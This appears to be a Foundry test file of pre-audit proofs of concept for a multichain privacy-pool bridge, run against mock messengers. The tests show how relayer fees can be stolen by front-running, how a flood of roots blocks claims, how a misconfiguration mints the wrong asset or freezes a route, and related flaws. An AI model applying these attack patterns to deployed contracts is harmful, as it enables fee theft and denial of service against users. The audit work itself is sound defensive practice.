// SPDX-License-Identifier: MIT OR Apache-2.0
pragma solidity 0.8.33;

import {R3Lib} from "../../src/registry/R3Lib.sol";
import {L1ToL2} from "../../src/registry/L1ToL2.sol";
import {R3MockMessenger} from "../../src/registry/R3MockMessenger.sol";
import {PrivatePoolV2X} from "../../src/multichain/PrivatePoolV2X.sol";
import {P00lOutbox} from "../../src/multichain/P00lOutbox.sol";
import {P00lInbox} from "../../src/multichain/P00lInbox.sol";
import {P00lHubL1} from "../../src/multichain/P00lHubL1.sol";
import {MultichainTestAsset} from "../../src/multichain/MultichainTestAsset.sol";
import {RootMsg, P00lLib} from "../../src/multichain/P00lLib.sol";
import {
    MockL2ToL1MessagePasser,
    MockOpPortal,
    MockArbSys,
    MockArbBridge,
    MockArbOutbox
} from "../../src/multichain/P00lMocks.sol";
import {MockSplitVerifier, MockSwitch} from "../multichain/MultichainMocks.sol";
import {MultichainBase} from "../multichain/MultichainBase.sol";

/// R-1 (messaging and value) proofs of concept for the multichain p00ls pre-audit.
/// Scratch tests: they do not change contracts/src. Local testing only (mock messengers,
/// mock split verifier), on the harness of test/multichain.
contract R1MessagingValuePoC is MultichainBase {
    address internal constant ATTACKER = address(0xa77ac);

    /// 0: as the harness; 1: L1 -> A route table with the two ids swapped; 2: L1 -> A route table
    /// naming an id that A's p00l does not list for asset slot 1.
    uint8 internal mode;
    uint32 internal constant BOGUS_ID = 12345;

    function setUp() public {
        _deployAll();
    }

    // ------------------------------------------------------------------ redeploy with a route mutation

    /// `_deployAll` of the harness, with the hub chain's route to A changed per `mode_`.
    function _redeploy(uint8 mode_) internal {
        mode = mode_;
        // A fresh nonce range: every contract below is new.
        vm.chainId(L1);
        verifier = new MockSplitVerifier();
        sw = new MockSwitch();
        r3 = new R3MockMessenger();
        portal = new MockOpPortal();
        arbOutbox = new MockArbOutbox();
        arbBridge = new MockArbBridge(address(arbOutbox));
        arbOutbox.setBridge(arbBridge);
        vm.chainId(A);
        passer = new MockL2ToL1MessagePasser();
        vm.chainId(B);
        arbSys = new MockArbSys();

        uint256 n = vm.getNonce(address(this));
        address[5][3] memory at;
        for (uint256 k; k < 3; ++k) {
            for (uint256 j; j < 5; ++j) {
                at[k][j] = vm.computeCreateAddress(address(this), n + 5 * k + j);
            }
            ids[chains[k]] =
                [P00lLib.assetId(chains[k], at[k][2], at[k][0]), P00lLib.assetId(chains[k], at[k][2], at[k][1])];
        }
        address hubAt = vm.computeCreateAddress(address(this), n + 15);
        for (uint256 k; k < 3; ++k) {
            uint256 c = chains[k];
            vm.chainId(c);
            tk[c][0] = new MultichainTestAsset("mUSD multichain (no value)", "mUSD", 6, at[k][4], HOLDER, SUPPLY, L1);
            tk[c][1] = new MultichainTestAsset("mBTC multichain (no value)", "mBTC", 8, at[k][4], HOLDER, SUPPLY, L1);
            pool[c] = _newPool(c, at[k][3], at[k][4]);
            P00lOutbox.Config memory cfg = _outConfig(k, at, hubAt);
            if (c == L1) {
                // route0 of the hub chain is the route to A.
                assertEq(cfg.route0.destChainId, A);
                // Adapted after the audit fix (the route names destination tokens, the outbox derives
                // the ids): mode 1 swaps A's two tokens, mode 2 names a token A does not list.
                if (mode_ == 1) cfg.route0.dstTokens = [at[1][1], at[1][0], address(0), address(0)];
                if (mode_ == 2) cfg.route0.dstTokens = [at[1][0], address(uint160(BOGUS_ID)), address(0), address(0)];
            }
            outbox[c] = new P00lOutbox(cfg);
            inbox[c] = new P00lInbox(
                address(pool[c]),
                hubAt,
                P00lInbox.InRoute(chains[(k + 1) % 3], at[(k + 1) % 3][3]),
                P00lInbox.InRoute(chains[(k + 2) % 3], at[(k + 2) % 3][3])
            );
            assertEq(address(inbox[c]), at[k][4], "inbox address");
        }
        vm.chainId(L1);
        hub = new P00lHubL1(
            P00lHubL1.Config({
                entrySwitch: address(sw),
                localInbox: address(inbox[L1]),
                spoke0: P00lHubL1.Spoke(A, at[1][3], at[1][4], P00lLib.L2_OP, address(portal), L1ToL2.MOCK, address(r3), MIN_GAS),
                spoke1: P00lHubL1.Spoke(B, at[2][3], at[2][4], P00lLib.L2_ARB, address(arbBridge), L1ToL2.MOCK, address(r3), MIN_GAS)
            })
        );
        assertEq(address(hub), hubAt, "hub address");
        delete queue;
        vm.recordLogs();
        vm.startPrank(HOLDER);
        tk[L1][0].approve(address(pool[L1]), type(uint256).max);
        tk[L1][1].approve(address(pool[L1]), type(uint256).max);
        pool[L1].deposit(ids[L1][0], 1e11, _fresh(), new bytes(1185));
        pool[L1].deposit(ids[L1][1], 1e11, _fresh(), new bytes(1185));
        vm.stopPrank();
    }

    function _sumSupply(uint256 ai) internal view returns (uint256 s) {
        for (uint256 k; k < 3; ++k) {
            s += tk[chains[k]][ai].totalSupply();
        }
    }

    function _fundA() internal {
        _exit(L1, A, 0, D0c, 0, 0);
        _exit(L1, A, 1, D1b, 0, 0);
        _carry(L1, A);
        _claim(A, L1, 0, 0, false);
    }

    // ------------------------------------------------------------------ R1-01: forward front-run

    /// Path (ii): the honest carrier proves and finalizes the L2 -> L1 withdrawal on L1 (the
    /// expensive part: ~600k L1 gas on OP), then sends `forward`. Anyone who copies the forward
    /// first takes the 90 % share; the carrier's own forward is stale and earns nothing.
    function test_R1_01_forwardFrontRunTakesForwarderShare() public {
        _fundA();
        _exit(A, L1, 0, D0a, 1000, 0);
        uint256 q = queue.length;
        _push(A, L1, CARRIER);
        RootMsg memory m = _rootMsgOf(q);
        // The honest carrier (FORWARDER) finalizes on L1 ...
        assertTrue(_deliver(q), "finalized by the honest carrier");
        // ... the attacker's copy of the forward lands first ...
        _forward(m, ATTACKER);
        // ... and the carrier's forward is stale.
        _forward(m, FORWARDER);
        assertEq(tk[L1][0].balanceOf(ATTACKER), 900, "attacker paid the 90 % share");
        assertEq(tk[L1][0].balanceOf(FORWARDER), 0, "the finalizer earns nothing");
    }

    /// Path (i): `push` names any beneficiary; a copy of the carrier's push that lands first takes
    /// every carry fee of the batch, the carrier's push is stale and earns nothing.
    function test_R1_01b_pushCopyTakesAllPathIFees() public {
        _exit(L1, A, 0, D0a, 1000, 0);
        uint256 q = queue.length;
        _push(L1, A, ATTACKER); // the copy, ordered first
        _push(L1, A, CARRIER); // the carrier's own
        assertTrue(_deliver(q));
        assertTrue(_deliver(q + 1));
        assertEq(tk[A][0].balanceOf(ATTACKER), 1000, "copy paid all fees");
        assertEq(tk[A][0].balanceOf(CARRIER), 0, "carrier paid nothing");
    }

    // ------------------------------------------------------------------ R1-02: root flood blocks claims

    /// Every accepted root overwrites one of the 64 ring slots and a claim needs a root at least
    /// `claimDelay` old: 64 accepted roots inside one `claimDelay` leave no claimable root on the
    /// route. The inbox accepts any number of roots per route (one new leaf each), so a cheap exit
    /// + push per root keeps every claim on the route refused for as long as it is repeated.
    function test_R1_02_rootFloodBlocksAllClaimsOnRoute() public {
        // An honest note arrives and is claimable after claimDelay.
        _exit(L1, A, 0, D0b, 0, 0);
        _carry(L1, A);
        vm.warp(vm.getBlockTimestamp() + CLAIM_DELAY);
        // The attacker: 64 exits of the smallest denomination, one push each.
        for (uint256 i; i < 64; ++i) {
            _exit(L1, A, 1, D1a, 0, 0);
            _carry(L1, A);
        }
        vm.chainId(A);
        uint8 route = _rt(A, L1);
        for (uint256 s; s < 64; ++s) {
            assertEq(uint256(pool[A].foreignAt(route, s)), vm.getBlockTimestamp(), "every slot is young");
        }
        // The honest claim (under any slot's root) is refused.
        (uint256 root, uint256 ri,) = pool[A].currentForeignRoot(route);
        PrivatePoolV2X.TxArgs memory t = _txArgs(root, ri, 0);
        PrivatePoolV2X.ExtData memory e = _ext(address(0), 0, 0);
        t.proof = abi.encode("part1", ++ctr);
        vm.prank(RELAYER);
        vm.expectRevert(PrivatePoolV2X.RootTooYoung.selector);
        pool[A].transactPart1(t, _head(e));
        // The attacker's notes are not lost: it claims them back later, so the flood costs gas only.
        assertEq(inbox[A].mintedIn(route, 1), 64 * uint256(D1a));
    }

    // ------------------------------------------------------------------ R1-03: swapped ids

    /// The outbox's pinned table is only checked for shape (nonzero where listed, distinct, below
    /// p - 1). Two swapped ids pass, and each burn of mUSD on the hub chain mints mBTC on A: the
    /// per-asset supply invariant I-M1 breaks (mBTC supply above its fixed supply, mUSD below).
    function test_R1_03_swappedDstIdsMintTheWrongAsset() public {
        _redeploy(1);
        uint256 usd0 = _sumSupply(0);
        uint256 btc0 = _sumSupply(1);
        assertEq(btc0, SUPPLY);
        _exit(L1, A, 0, D0c, 1000, 0); // burn 1e8 + 1000 mUSD on L1
        _carry(L1, A);
        assertEq(tk[A][1].balanceOf(address(pool[A])), D0c, "A's p00l got mBTC for burned mUSD");
        assertEq(_sumSupply(1), SUPPLY + D0c + 1000, "mBTC above its fixed supply");
        assertEq(_sumSupply(0), usd0 - D0c - 1000, "mUSD burned, minted nowhere");
        assertEq(inbox[A].mintedIn(_rt(A, L1), 0), D0c, "the inbox books it as slot 0");
    }

    // ------------------------------------------------------------------ R1-04: unlisted id freezes a route

    /// A table entry that the destination p00l does not list: every delivery reverts in
    /// `assetToken` (UnknownAsset). Roots are cumulative, so the bad delta is in every later root:
    /// the route is frozen for every asset, forever (no admin, immutable), while the source keeps
    /// accepting and burning exits on it. On an OP deposit the revert is silent (no replay).
    function test_R1_04_unlistedDstIdFreezesTheRouteForever() public {
        _redeploy(2);
        _exit(L1, A, 0, D0c, 0, 0); // asset 0: a good id
        _exit(L1, A, 1, D1b, 0, 0); // asset 1: the bad id
        uint256 q = queue.length;
        _push(L1, A, CARRIER);
        assertFalse(_deliver(q), "delivery reverts");
        // Later exits of the good asset only: still frozen.
        for (uint256 i; i < 3; ++i) {
            _exit(L1, A, 0, D0a, 0, 0);
            q = queue.length;
            _push(L1, A, CARRIER);
            assertFalse(_deliver(q), "every later root reverts too");
        }
        assertEq(inbox[A].stateOf(_rt(A, L1)).leafCount, 0, "nothing ever accepted");
        assertEq(outbox[L1].burnedOut(A, 0), uint256(D0c) + 3 * D0a, "burned on L1, never minted");
        vm.chainId(L1);
        assertTrue(outbox[L1].exitsOpen(), "the source keeps taking exits");
    }

    // ------------------------------------------------------------------ R1-05: spoke pause lag

    /// The hub chain's exits stop the moment the switch closes; a spoke's exits stop only once
    /// someone calls `pushPause` (unpaid) and the message is delivered.
    function test_R1_05_spokeExitsStayOpenAfterSwitchCloses() public {
        _fundA();
        sw.set(true);
        vm.chainId(L1);
        assertFalse(outbox[L1].exitsOpen(), "hub chain closed at once");
        vm.chainId(A);
        assertTrue(outbox[A].exitsOpen(), "spoke still open");
        _exit(A, B, 0, D0a, 0, 0); // accepted while the switch is closed
        vm.chainId(A);
        assertEq(outbox[A].leafCountOf(B), 1);
    }

    // ------------------------------------------------------------------ R1-06: TreeFull not in checkExit

    /// `checkExit` (part 1) does not check the route tree's capacity; `record` (part 2) does. At
    /// 2^24 leaves part 1 locks the notes and part 2 always reverts until the lock expires.
    function test_R1_06_checkExitMissesTreeFull() public {
        _exit(L1, A, 0, D0a, 0, 0);
        vm.chainId(L1);
        bytes32 slot = keccak256(abi.encode(A, uint256(0)));
        assertEq(uint256(vm.load(address(outbox[L1]), slot)) & type(uint64).max, 1, "slot of leafCount");
        vm.store(address(outbox[L1]), slot, bytes32(uint256(1 << 24)));
        assertEq(outbox[L1].leafCountOf(A), 1 << 24);
        (uint256 root, uint256 ri) = pool[L1].currentRoot();
        PrivatePoolV2X.TxArgs memory t = _txArgs(root, ri, ids[L1][0]);
        PrivatePoolV2X.ExtData memory e = _ext(address(outbox[L1]), D0a, 0);
        PrivatePoolV2X.Exit memory x = PrivatePoolV2X.Exit(A, address(pool[A]), _fresh(), 0);
        bytes memory part1 = abi.encode("part1", ++ctr);
        t.proof = part1;
        PrivatePoolV2X.ExtHead memory h = _head(e);
        bytes memory state = pool[L1].part1State(t, h, pool[L1].exitHashHead(h, x));
        vm.prank(RELAYER);
        pool[L1].transactPart1Exit(t, h, x); // accepted: notes locked
        t.proof = abi.encode(keccak256(part1));
        vm.prank(RELAYER);
        vm.expectRevert(P00lOutbox.TreeFull.selector);
        pool[L1].transactPart2Exit(t, e, x, state);
    }

    // ------------------------------------------------------------------ R1-07: same-address test asset

    /// The design deploys each test asset "with the same arguments on the three test chains
    /// (CREATE2: the same address on all)", but `minter` is a constructor argument and must be
    /// each chain's inbox, whose own init code differs per chain (its two inbound routes). So the
    /// CREATE2 addresses of the inboxes differ, and one asset address cannot carry a correct
    /// minter on all three chains.
    function test_R1_07_sameAddressAssetCannotHaveEachChainsInbox() public view {
        bytes32 salt = keccak256("p00rtal-mc-inbox");
        address factory = address(0x4e59b44847b379578588920cA78FbF26c0B4956C);
        bytes32 hL1 = keccak256(
            abi.encodePacked(
                type(P00lInbox).creationCode,
                abi.encode(
                    address(pool[L1]),
                    address(hub),
                    P00lInbox.InRoute(A, address(outbox[A])),
                    P00lInbox.InRoute(B, address(outbox[B]))
                )
            )
        );
        bytes32 hA = keccak256(
            abi.encodePacked(
                type(P00lInbox).creationCode,
                abi.encode(
                    address(pool[A]),
                    address(hub),
                    P00lInbox.InRoute(B, address(outbox[B])),
                    P00lInbox.InRoute(L1, address(outbox[L1]))
                )
            )
        );
        address inL1 = vm.computeCreate2Address(salt, hL1, factory);
        address inA = vm.computeCreate2Address(salt, hA, factory);
        assertTrue(inL1 != inA, "inbox CREATE2 addresses differ per chain");
        bytes32 tL1 = keccak256(
            abi.encodePacked(
                type(MultichainTestAsset).creationCode, abi.encode("mUSD", "mUSD", uint8(6), inL1, HOLDER, SUPPLY, L1)
            )
        );
        bytes32 tA = keccak256(
            abi.encodePacked(
                type(MultichainTestAsset).creationCode, abi.encode("mUSD", "mUSD", uint8(6), inA, HOLDER, SUPPLY, L1)
            )
        );
        assertTrue(
            vm.computeCreate2Address(salt, tL1, factory) != vm.computeCreate2Address(salt, tA, factory),
            "so the asset addresses differ too"
        );
    }
}
